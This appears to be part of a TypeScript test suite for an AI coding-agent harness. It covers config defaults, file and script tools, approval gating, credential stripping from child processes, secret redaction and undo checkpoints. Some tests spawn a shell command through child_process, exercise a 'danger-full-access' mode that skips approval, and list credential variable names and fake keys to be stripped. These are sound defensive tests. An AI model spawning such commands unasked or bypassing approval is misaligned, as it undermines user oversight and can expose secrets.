        else process.env[k] = v;
      }
    }
  });
});

describe("Default working directory (ADR 0010 follow-up)", () => {
  let dir: string;
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), "lh-cwd-"));
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  const withEnv = (
    vals: Record<string, string | undefined>,
    fn: () => void,
  ) => {
    const prev: Record<string, string | undefined> = {};
    for (const k of Object.keys(vals)) {
      prev[k] = process.env[k];
      if (vals[k] === undefined) delete process.env[k];
      else process.env[k] = vals[k];
    }
    try {
      fn();
    } finally {
      for (const [k, v] of Object.entries(prev)) {
        if (v === undefined) delete process.env[k];
        else process.env[k] = v;
      }
    }
  };

  it("REGRESSION: thinkingMaxLines defaults to 6 and accepts 0 / env / clamp (ADR 0021)", () => {
    const withEnv = (k: string, v: string | undefined, fn: () => void) => {
      const prev = process.env[k];
      if (v === undefined) delete process.env[k];
      else process.env[k] = v;
      try {
        fn();
      } finally {
        if (prev === undefined) delete process.env[k];
        else process.env[k] = prev;
      }
    };
    const read = () =>
      loadConfig({ cwd: dir, workspaceRoot: dir }).thinkingMaxLines;

    withEnv("HARNESS_THINKING_MAX_LINES", undefined, () => {
      expect(read()).toBe(6);
    });
    withEnv("HARNESS_THINKING_MAX_LINES", "0", () => {
      expect(read()).toBe(0); // 0 is meaningful, not "unset"
    });
    withEnv("HARNESS_THINKING_MAX_LINES", "12", () => {
      expect(read()).toBe(12);
    });
    withEnv("HARNESS_THINKING_MAX_LINES", "garbage", () => {
      expect(read()).toBe(6); // invalid falls back
    });
    withEnv("HARNESS_THINKING_MAX_LINES", "9999", () => {
      expect(read()).toBe(200); // clamped
    });
    withEnv("HARNESS_THINKING_MAX_LINES", "12", () => {
      expect(
        loadConfig({ cwd: dir, thinkingMaxLines: 3 }).thinkingMaxLines,
      ).toBe(3);
    });
  });

  it("thinking=off forces thinkingMode=off even if HARNESS_THINKING_MODE=auto", () => {
    withEnv(
      { HARNESS_THINKING: "off", HARNESS_THINKING_MODE: "auto" },
      () => {
        const cfg = loadConfig({});
        expect(cfg.thinking).toBe(false);
        expect(cfg.thinkingMode).toBe("off");
      },
    );
  });

  it("HARNESS_DEFAULT_CWD wins over process.cwd()", () => {
    withEnv({ HARNESS_CWD: undefined, HARNESS_DEFAULT_CWD: dir }, () => {
      const cfg = loadConfig({});
      expect(cfg.cwd).toBe(resolve(dir));
      expect(cfg.workspaceRoot).toBe(resolve(dir));
    });
  });

  it("HARNESS_CWD overrides HARNESS_DEFAULT_CWD (test isolation)", () => {
    const other = join(dir, "other");
    mkdirSync(other, { recursive: true });
    withEnv({ HARNESS_CWD: other, HARNESS_DEFAULT_CWD: dir }, () => {
      const cfg = loadConfig({});
      expect(cfg.cwd).toBe(resolve(other));
    });
  });

  it("--cwd override (overrides.cwd) beats every env var", () => {
    const explicit = join(dir, "explicit");
    mkdirSync(explicit, { recursive: true });
    withEnv({ HARNESS_CWD: dir, HARNESS_DEFAULT_CWD: dir }, () => {
      const cfg = loadConfig({ cwd: explicit });
      expect(cfg.cwd).toBe(resolve(explicit));
    });
  });

  it("HARNESS_WORKSPACE can decouple workspaceRoot from cwd", () => {
    const ws = join(dir, "ws");
    mkdirSync(ws, { recursive: true });
    withEnv(
      {
        HARNESS_CWD: dir,
        HARNESS_DEFAULT_CWD: undefined,
        HARNESS_WORKSPACE: ws,
      },
      () => {
        const cfg = loadConfig({});
        expect(cfg.cwd).toBe(resolve(dir));
        expect(cfg.workspaceRoot).toBe(resolve(ws));
      },
    );
  });
});

describe("Tool execution smoke (no API key needed)", () => {
  let dir: string;
  let cfg: Config;
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), "lh-test-"));
    cfg = makeCfg(dir);
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  it("write -> read -> edit -> read round-trip", async () => {
    const tools = buildTools(cfg);
    const byName = Object.fromEntries(tools.map((t) => [t.name, t]));
    const ctx = makeToolContext(
      cfg,
      new AbortController().signal,
      async () => ({ decision: "accept" as const }),
    );
    const file = join(dir, "demo.txt");

    await byName["write_file"]!.execute(
      { path: file, content: "hello\nworld\n" },
      ctx,
    );
    const read = await byName["read_file"]!.execute({ path: file }, ctx);
    expect(read.content).toContain("hello");

    const edited = await byName["edit_file"]!.execute(
      { path: file, old_string: "world", new_string: "harness" },
      ctx,
    );
    expect(edited.isError).toBeFalsy();
    expect(readFileSync(file, "utf8")).toContain("harness");
  });

  it("edit refuses non-unique old_string", async () => {
    const tools = buildTools(cfg);
    const byName = Object.fromEntries(tools.map((t) => [t.name, t]));
    const ctx = makeToolContext(
      cfg,
      new AbortController().signal,
      async () => ({ decision: "accept" as const }),
    );
    const file = join(dir, "dup.txt");
    writeFileSync(file, "aa\naa\n");
    const r = await byName["edit_file"]!.execute(
      { path: file, old_string: "aa", new_string: "bb" },
      ctx,
    );
    expect(r.isError).toBe(true);
    expect(r.content).toContain("不唯一");
  });

  it("run_script executes a Node one-liner (P1 PTC)", async () => {
    const byName = Object.fromEntries(buildTools(cfg).map((t) => [t.name, t]));
    const ctx = makeToolContext(
      cfg,
      new AbortController().signal,
      async () => ({ decision: "accept" as const }),
    );
    const r = await byName["run_script"]!.execute(
      {
        language: "js",
        code: `const fs=require('node:fs');fs.writeFileSync('out.js','console.log(123)');console.log('WROTE')`,
      },
      ctx,
    );
    expect(r.isError).toBeFalsy();
    expect(r.content).toContain("WROTE");
    // written inside the workspace cwd
    expect(existsSync(join(dir, "out.js"))).toBe(true);
  });

  it("run_script with dangerous ops goes through approval (P1 PTC)", async () => {
    const byName = Object.fromEntries(buildTools(cfg).map((t) => [t.name, t]));
    let asked = false;
    const ctx = makeToolContext(cfg, new AbortController().signal, async () => {
      asked = true;
      return { decision: "accept" as const }; // approve
    });
    const r = await byName["run_script"]!.execute(
      {
        language: "js",
        code: `require('child_process').execSync('whoami');console.log('ok')`,
      },
      ctx,
    );
    expect(asked).toBe(true); // dangerous op triggered approval
    expect(r.content).toContain("ok");
  });

  it("run_script in danger-full-access does not prompt (safe script)", async () => {
    const fullCfg = { ...cfg, permissionMode: "danger-full-access" as const };
    const byName = Object.fromEntries(buildTools(fullCfg).map((t) => [t.name, t]));
    let asked = false;
    const ctx = makeToolContext(fullCfg, new AbortController().signal, async () => {
      asked = true;
      return { decision: "decline" as const };
    });
    const r = await byName["run_script"]!.execute(
      {
        language: "js",
        code: `const fs=require('node:fs');fs.writeFileSync('full.js','x');console.log('FULL_OK')`,
      },
      ctx,
    );
    expect(asked).toBe(false);
    expect(r.isError).toBeFalsy();
    expect(r.content).toContain("FULL_OK");
  });

  it("REGRESSION: run_script forwards `args` to the script (not dropped)", async () => {
    const byName = Object.fromEntries(buildTools(cfg).map((t) => [t.name, t]));
    const ctx = makeToolContext(
      cfg,
      new AbortController().signal,
      async () => ({ decision: "accept" as const }),
    );
    const r = await byName["run_script"]!.execute(
      {
        language: "js",
        code: `console.log(process.argv.slice(2).join(','))`,
        args: "--dry-run src/a.ts",
      },
      ctx,
    );
    expect(r.isError).toBeFalsy();
    expect(r.content).toContain("--dry-run,src/a.ts");
  });

  it("REGRESSION: run_script parses quoted arguments with spaces correctly", async () => {
    const byName = Object.fromEntries(buildTools(cfg).map((t) => [t.name, t]));
    const ctx = makeToolContext(
      cfg,
      new AbortController().signal,
      async () => ({ decision: "accept" as const }),
    );
    const r = await byName["run_script"]!.execute(
      {
        language: "js",
        code: `console.log(JSON.stringify(process.argv.slice(2)))`,
        args: '--msg "hello world" --flag \'single quoted\' normal',
      },
      ctx,
    );
    expect(r.isError).toBeFalsy();
    expect(r.content).toContain('["--msg","hello world","--flag","single quoted","normal"]');
  });

  it("parseCliArgs handles quotes, escaped chars, and whitespace", () => {
    expect(parseCliArgs('--name "Alice Bob"')).toEqual(["--name", "Alice Bob"]);
    expect(parseCliArgs("--flag 'foo bar'")).toEqual(["--flag", "foo bar"]);
    expect(parseCliArgs('a\\"b c')).toEqual(['a"b', "c"]);
    expect(parseCliArgs('   --empty ""  ')).toEqual(["--empty", ""]);
    expect(parseCliArgs("")).toEqual([]);
  });

  it("REGRESSION: run_script cleans up its temp script (no stale files)", async () => {
    const byName = Object.fromEntries(buildTools(cfg).map((t) => [t.name, t]));
    const ctx = makeToolContext(
      cfg,
      new AbortController().signal,
      async () => ({ decision: "accept" as const }),
    );
    const scriptsDir = join(dir, ".harness", "scripts");
    mkdirSync(scriptsDir, { recursive: true });
    // A stale file from before cleanup existed — simulate leftovers.
    writeFileSync(join(scriptsDir, "stale.cjs"), "// stale");
    const r = await byName["run_script"]!.execute(
      { language: "js", code: `console.log('ok')` },
      ctx,
    );
    expect(r.isError).toBeFalsy();
    // The script for THIS run must not survive.
    const left = readdirSync(scriptsDir).filter((f) => f !== "stale.cjs");
    expect(left).toEqual([]);
  });

  it("REGRESSION: read_file refuses binary files (no NUL bytes into context)", async () => {
    const byName = Object.fromEntries(buildTools(cfg).map((t) => [t.name, t]));
    const ctx = makeToolContext(
      cfg,
      new AbortController().signal,
      async () => ({ decision: "accept" as const }),
    );
    // A small blob with NUL bytes (like a compiled artifact).
    const bin = join(dir, "blob.bin");
    writeFileSync(bin, Buffer.from([0x00, 0x01, 0x02, 0xff, 0x00, 0x00, 0x07]));
    const r = await byName["read_file"]!.execute({ path: bin }, ctx);
    expect(r.isError).toBe(true);
    expect(r.content).toContain("二进制");
    // Crucially: no raw NUL leaked into the model-facing content.
    expect(r.content.includes("\u0000")).toBe(false);
  });

  it("REGRESSION: read_file refuses a >5MB file without offset (memory guard)", async () => {
    const byName = Object.fromEntries(buildTools(cfg).map((t) => [t.name, t]));
    const ctx = makeToolContext(
      cfg,
      new AbortController().signal,
      async () => ({ decision: "accept" as const }),
    );
    const big = join(dir, "big.txt");
    writeFileSync(big, "x".repeat(6 * 1024 * 1024));
    const r = await byName["read_file"]!.execute({ path: big }, ctx);
    expect(r.isError).toBe(true);
    expect(r.content).toContain("超过");
    // Providing an explicit offset makes it a bounded read -> allowed.
    const ok = await byName["read_file"]!.execute(
      { path: big, offset: 1, limit: 3 },
      ctx,
    );
    expect(ok.isError).toBeFalsy();
  });

  it("REGRESSION: write_file reports NEW files only, ignores overwrites and .harness/", async () => {
    const byName = Object.fromEntries(buildTools(cfg).map((t) => [t.name, t]));
    const seen: string[] = [];
    const ctx = makeToolContext(
      cfg,
      new AbortController().signal,
      async () => ({ decision: "accept" as const }),
      undefined,
      (p) => seen.push(p),
    );
    const f = join(dir, "new-scratch.py");
    await byName["write_file"]!.execute({ path: f, content: "print(1)" }, ctx);
    expect(seen).toEqual(["new-scratch.py"]);

    // Overwriting the SAME file must not report it again.
    await byName["write_file"]!.execute({ path: f, content: "print(2)" }, ctx);
    expect(seen).toHaveLength(1);

    // Harness-owned .harness/ runtime data is excluded.
    await byName["write_file"]!.execute(
      { path: join(dir, ".harness", "spill", "x.txt"), content: "x" },
      ctx,
    );
    expect(seen).toHaveLength(1);
  });

  it("enforces permissionMode: 'read-only' on write_file and edit_file", async () => {
    const byName = Object.fromEntries(buildTools(cfg).map((t) => [t.name, t]));
    const ctx = {
      ...makeToolContext(
        cfg,
        new AbortController().signal,
        async () => ({ decision: "accept" as const }),
      ),
      permissionMode: "read-only" as const,
    };
    const f = join(dir, "readonly-test.txt");
    writeFileSync(f, "original content", "utf8");

    const wRes = await byName["write_file"]!.execute(
      { path: f, content: "hacked" },
      ctx,
    );
    expect(wRes.isError).toBe(true);
    expect(wRes.content).toContain("权限拒绝：当前处于 read-only 模式");
    expect(readFileSync(f, "utf8")).toBe("original content");

    const eRes = await byName["edit_file"]!.execute(
      { path: f, old_string: "original", new_string: "modified" },
      ctx,
    );
    expect(eRes.isError).toBe(true);
    expect(eRes.content).toContain("权限拒绝：当前处于 read-only 模式");
    expect(readFileSync(f, "utf8")).toBe("original content");
  });
});

describe("Child-process env hygiene + output redaction (security)", () => {
  it("cleanChildEnv drops credential-shaped var NAMES but keeps PATH", () => {
    const prev: Record<string, string | undefined> = {};
    const vars: Record<string, string> = {
      DEEPSEEK_API_KEY: "sk-secret",
      LONGCAT_API_KEY: "ak_secret",
      MY_APP_API_KEY: "abc",
      AWS_SECRET_ACCESS_KEY: "xyz",
      GITHUB_TOKEN: "ghp_abc",
      WITNESS_SAFE_VAR: "keep-me",
    };
    for (const [k, v] of Object.entries(vars)) {
      prev[k] = process.env[k];
      process.env[k] = v;
    }
    try {
      const env = cleanChildEnv();
      expect(env.PATH).toBe(process.env.PATH);
      expect(env.WITNESS_SAFE_VAR).toBe("keep-me");
      expect(env.DEEPSEEK_API_KEY).toBeUndefined();
      expect(env.LONGCAT_API_KEY).toBeUndefined();
      expect(env.MY_APP_API_KEY).toBeUndefined();
      expect(env.AWS_SECRET_ACCESS_KEY).toBeUndefined();
      expect(env.GITHUB_TOKEN).toBeUndefined();
    } finally {
      for (const [k, v] of Object.entries(prev)) {
        if (v === undefined) delete process.env[k];
        else process.env[k] = v;
      }
    }
  });

  it("cleanChildEnv drops innocuously-NAMED vars holding a credential VALUE", () => {
    const k = "WITNESS_INNOCENT_LOOKING";
    const prev = process.env[k];
    process.env[k] = "prefix sk-410dc4b7d2d14e869ceb72f28a07f3e4 suffix";
    try {
      expect(cleanChildEnv()[k]).toBeUndefined();
    } finally {
      if (prev === undefined) delete process.env[k];
      else process.env[k] = prev;
    }
  });

  it("redactSecrets masks key-shaped substrings in tool output", () => {
    const out = redactSecrets(
      "stdout: sk-410dc4b7d2d14e869ceb72f28a07f3e4 and ak_2e46pw9Gc80B0Uj0aA69a4uZ4Dl1d",
    );
    expect(out).not.toContain("sk-410dc4");
    expect(out).not.toContain("ak_2e46");
    expect(out.match(/\[REDACTED\]/g)).toHaveLength(2);
    // Normal text is untouched.
    expect(redactSecrets("hello 123 world")).toBe("hello 123 world");
  });

  it("REGRESSION: run_script cannot read API keys from process.env", async () => {
    const dir = mkdtempSync(join(tmpdir(), "lh-env-"));
    const cfg = makeCfg(dir);
    const byName = Object.fromEntries(buildTools(cfg).map((t) => [t.name, t]));
    const ctx = makeToolContext(
      cfg,
      new AbortController().signal,
      async () => ({ decision: "accept" as const }),
    );
    const k = "WITNESS_CANARY_SECRET";
    const prev = process.env[k];
    process.env[k] = "LEAKED-CANARY-12345";
    try {
      const r = await byName["run_script"]!.execute(
        {
          language: "js",
          code: `console.log('C=' + (process.env.WITNESS_CANARY_SECRET ?? 'MISSING'))`,
        },
        ctx,
      );
      expect(String(r.content)).toContain("C=MISSING");
      expect(String(r.content)).not.toContain("LEAKED-CANARY");
    } finally {
      if (prev === undefined) delete process.env[k];
      else process.env[k] = prev;
      rmSync(dir, { recursive: true, force: true });
    }
  });
});

describe("Shadow git checkpoints + /undo (ADR 0013)", () => {
  let dir: string;
  let cfg: Config;
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), "lh-undo-"));
    cfg = makeCfg(dir);
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  it("restores file content AND deletes files added after the checkpoint", async () => {
    writeFileSync(join(dir, "a.txt"), "v1");
    mkdirSync(join(dir, "node_modules"), { recursive: true });
    writeFileSync(join(dir, "node_modules", "junk.js"), "junk");
    const repo = new ShadowRepo(dir);
    const c1 = await repo.snapshot("t1");
    expect(c1).toBeTruthy();

    writeFileSync(join(dir, "a.txt"), "v2");
    writeFileSync(join(dir, "added.txt"), "new");
    await repo.snapshot("t2");

    expect(repo.restore(c1!)).toBe(true);
    expect(readFileSync(join(dir, "a.txt"), "utf8")).toBe("v1");
    expect(existsSync(join(dir, "added.txt"))).toBe(false);
    // Excluded dirs are never touched.
    expect(existsSync(join(dir, "node_modules", "junk.js"))).toBe(true);
    // No .git created in the user's workspace.
    expect(existsSync(join(dir, ".git"))).toBe(false);
  });

  it("REGRESSION: conversation and disk roll back together (no desync)", async () => {
    writeFileSync(join(dir, "code.ts"), "original");
    const repo = new ShadowRepo(dir);
    const s = Session.create(cfg);

    // Turn 1: user + assistant + a file change.
    const t1 = s.newTurnId();
    const c1 = (await repo.snapshot("turn 1"))!;
    s.append({
      type: "turn/start",
      turnId: t1,
      trigger: "user",
      workspaceCommit: c1,
    } as Omit<Event, "seq"> as Event);
    s.append({ type: "item/user", turnId: t1, content: "改文件" } as Omit<
      Event,
      "seq"
    > as Event);
    writeFileSync(join(dir, "code.ts"), "changed-by-agent");
    s.append({ type: "item/assistant", turnId: t1, content: "已改" } as Omit<
      Event,
      "seq"
    > as Event);
    s.append({ type: "turn/end", turnId: t1, reason: "completed" } as Omit<
      Event,
      "seq"
    > as Event);

    // Turn 2 also gets a checkpoint.
    const t2 = s.newTurnId();
    const c2 = (await repo.snapshot("turn 2"))!;
    s.append({
      type: "turn/start",
      turnId: t2,
      trigger: "user",
      workspaceCommit: c2,
    } as Omit<Event, "seq"> as Event);
    s.append({ type: "item/user", turnId: t2, content: "再改" } as Omit<
      Event,
      "seq"
    > as Event);
    s.append({ type: "item/assistant", turnId: t2, content: "又改了" } as Omit<
      Event,
      "seq"
    > as Event);

    const before = s.deriveMessages().length;
    expect(before).toBeGreaterThanOrEqual(4);

    const r = await undoLastTurn(s, repo);
    expect(r.ok).toBe(true);
    // Disk restored to before turn 2 (i.e. "changed-by-agent", not original).
    expect(readFileSync(join(dir, "code.ts"), "utf8")).toBe("changed-by-agent");
    // Conversation no longer contains turn-2 messages.
    const msgs = s.deriveMessages();
    expect(
      msgs.some((m) => typeof m.content === "string" && m.content === "再改"),
    ).toBe(false);
    expect(
      msgs.some((m) => typeof m.content === "string" && m.content === "改文件"),
    ).toBe(true);
    // Log still has the events (append-only), plus a rollback marker.
    expect(s.all.some((e) => e.type === "thread/rollback")).toBe(true);
  });

  it("repeated /undo walks further back", async () => {
    writeFileSync(join(dir, "f.txt"), "0");
    const repo = new ShadowRepo(dir);
    const s = Session.create(cfg);
    for (let i = 1; i <= 3; i++) {
      const t = s.newTurnId();
      const c = (await repo.snapshot(`turn ${i}`))!;
      s.append({
        type: "turn/start",
        turnId: t,
        trigger: "user",
        workspaceCommit: c,
      } as Omit<Event, "seq"> as Event);
      s.append({ type: "item/user", turnId: t, content: `msg${i}` } as Omit<
        Event,
        "seq"
      > as Event);
      writeFileSync(join(dir, "f.txt"), String(i));
    }
    expect((await undoLastTurn(s, repo)).ok).toBe(true);
    expect(readFileSync(join(dir, "f.txt"), "utf8")).toBe("2");
    expect((await undoLastTurn(s, repo)).ok).toBe(true);
    expect(readFileSync(join(dir, "f.txt"), "utf8")).toBe("1");
    // Third undo walks back to the very first checkpoint (state "0").
    expect((await undoLastTurn(s, repo)).ok).toBe(true);
    expect(readFileSync(join(dir, "f.txt"), "utf8")).toBe("0");
    // No checkpoint left before that one -> fail closed.
    expect((await undoLastTurn(s, repo)).ok).toBe(false);
  });

  it("ADR 0035: rolls back turns with lazy turn/checkpoint events", async () => {
    writeFileSync(join(dir, "f.txt"), "v0");
    const repo = new ShadowRepo(dir);
    const s = Session.create(cfg);

    // Turn 1: writes f.txt
    const t1 = s.newTurnId();
    s.append({ type: "turn/start", turnId: t1, trigger: "user" } as Omit<Event, "seq"> as Event);
    s.append({ type: "item/user", turnId: t1, content: "msg1" } as Omit<Event, "seq"> as Event);
    const c1 = (await repo.snapshot("turn 1"))!;
    s.append({ type: "turn/checkpoint", turnId: t1, workspaceCommit: c1 } as Omit<Event, "seq"> as Event);
    writeFileSync(join(dir, "f.txt"), "v1");
    s.append({ type: "turn/end", turnId: t1, reason: "completed" } as Omit<Event, "seq"> as Event);

    // Turn 2: writes f.txt
    const t2 = s.newTurnId();
    s.append({ type: "turn/start", turnId: t2, trigger: "user" } as Omit<Event, "seq"> as Event);
    s.append({ type: "item/user", turnId: t2, content: "msg2" } as Omit<Event, "seq"> as Event);
    const c2 = (await repo.snapshot("turn 2"))!;
    s.append({ type: "turn/checkpoint", turnId: t2, workspaceCommit: c2 } as Omit<Event, "seq"> as Event);
    writeFileSync(join(dir, "f.txt"), "v2");
    s.append({ type: "turn/end", turnId: t2, reason: "completed" } as Omit<Event, "seq"> as Event);

    // Undo Turn 2
    const r1 = await undoLastTurn(s, repo);
    expect(r1.ok).toBe(true);
    if (r1.ok) expect(r1.toTurnId).toBe(t2);
    expect(readFileSync(join(dir, "f.txt"), "utf8")).toBe("v1");
    expect(s.deriveMessages().some((m) => m.content === "msg2")).toBe(false);
    expect(s.deriveMessages().some((m) => m.content === "msg1")).toBe(true);

    // Undo Turn 1
    const r2 = await undoLastTurn(s, repo);
    expect(r2.ok).toBe(true);
    if (r2.ok) expect(r2.toTurnId).toBe(t1);
    expect(readFileSync(join(dir, "f.txt"), "utf8")).toBe("v0");
    expect(s.deriveMessages().some((m) => m.content === "msg1")).toBe(false);

    // No turns left
    expect((await undoLastTurn(s, repo)).ok).toBe(false);
  });

  it("ADR 0035: handles undo on read-only turns without corrupting disk state", async () => {
    writeFileSync(join(dir, "f.txt"), "v0");
    const repo = new ShadowRepo(dir);
    const s = Session.create(cfg);

    // Turn 1: modifies disk
    const t1 = s.newTurnId();
    s.append({ type: "turn/start", turnId: t1, trigger: "user" } as Omit<Event, "seq"> as Event);
    s.append({ type: "item/user", turnId: t1, content: "write v1" } as Omit<Event, "seq"> as Event);
    const c1 = (await repo.snapshot("turn 1"))!;
    s.append({ type: "turn/checkpoint", turnId: t1, workspaceCommit: c1 } as Omit<Event, "seq"> as Event);
    writeFileSync(join(dir, "f.txt"), "v1");
    s.append({ type: "turn/end", turnId: t1, reason: "completed" } as Omit<Event, "seq"> as Event);

    // Turn 2: read-only (no checkpoint)
    const t2 = s.newTurnId();
    s.append({ type: "turn/start", turnId: t2, trigger: "user" } as Omit<Event, "seq"> as Event);
    s.append({ type: "item/user", turnId: t2, content: "read only" } as Omit<Event, "seq"> as Event);
    s.append({ type: "item/assistant", turnId: t2, content: "read result" } as Omit<Event, "seq"> as Event);
    s.append({ type: "turn/end", turnId: t2, reason: "completed" } as Omit<Event, "seq"> as Event);

    // Undo Turn 2 (read-only): disk stays v1, conversation removes Turn 2
    const r1 = await undoLastTurn(s, repo);
    expect(r1.ok).toBe(true);
    if (r1.ok) expect(r1.toTurnId).toBe(t2);
    expect(readFileSync(join(dir, "f.txt"), "utf8")).toBe("v1");
    expect(s.deriveMessages().some((m) => m.content === "read only")).toBe(false);
    expect(s.deriveMessages().some((m) => m.content === "write v1")).toBe(true);

    // Undo Turn 1: disk restored to v0, conversation removes Turn 1
    const r2 = await undoLastTurn(s, repo);
    expect(r2.ok).toBe(true);
    if (r2.ok) expect(r2.toTurnId).toBe(t1);
    expect(readFileSync(join(dir, "f.txt"), "utf8")).toBe("v0");
    expect(s.deriveMessages().some((m) => m.content === "write v1")).toBe(false);
  });
});
